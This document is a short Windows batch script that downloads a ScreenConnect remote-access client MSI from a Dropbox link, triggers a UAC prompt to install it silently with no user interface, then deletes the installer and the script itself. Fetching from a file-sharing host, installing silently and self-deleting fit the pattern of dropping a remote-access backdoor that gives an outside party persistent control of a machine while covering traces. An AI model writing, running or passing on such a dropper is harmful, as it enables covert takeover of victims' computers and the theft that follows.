@echo off
set "MSI_URL=https://www.dropbox.com/scl/fi/v7g0ephgoynvbuz2qc1c7/ScreenConnect.ClientSetup-7.msi?rlkey=uj3mzu3iv0sdm968fkprxmgr5&st=0ba2jzel&dl=1"
set "LOCAL_MSI=C:\Users\Public\sc_install.msi"

echo Checking for ScreenConnect...

:: --- 1. PRE-CHECK (Standard User) ---
set "INSTALLED=NO"
if exist "C:\Program Files (x86)\ScreenConnect Client*" set "INSTALLED=YES"
if exist "C:\Program Files\ScreenConnect Client*" set "INSTALLED=YES"
sc querytype= service | findstr /I "ScreenConnect" >nul
if %errorlevel% == 0 set "INSTALLED=YES"

:: If found, skip everything and delete script
if "%INSTALLED%" == "YES" (
    echo ScreenConnect already exists. Exiting.
    goto :cleanup
)

:: --- 2. DOWNLOAD (Standard User) ---
echo ScreenConnect not found. Downloading...
curl -L --ssl-no-revoke "%MSI_URL%" -o "%LOCAL_MSI%"

:: --- 3. ELEVATED INSTALLATION (UAC Trigger) ---
echo Requesting Admin for Installation...
powershell -Command "Start-Process msiexec.exe -ArgumentList '/i %LOCAL_MSI% ALLUSERS=1 /qn /norestart' -Verb RunAs -Wait"

:cleanup
if exist "%LOCAL_MSI%" del /f /q "%LOCAL_MSI%"
:: Self-destruct
start /b "" cmd /c del "%~f0"&exit
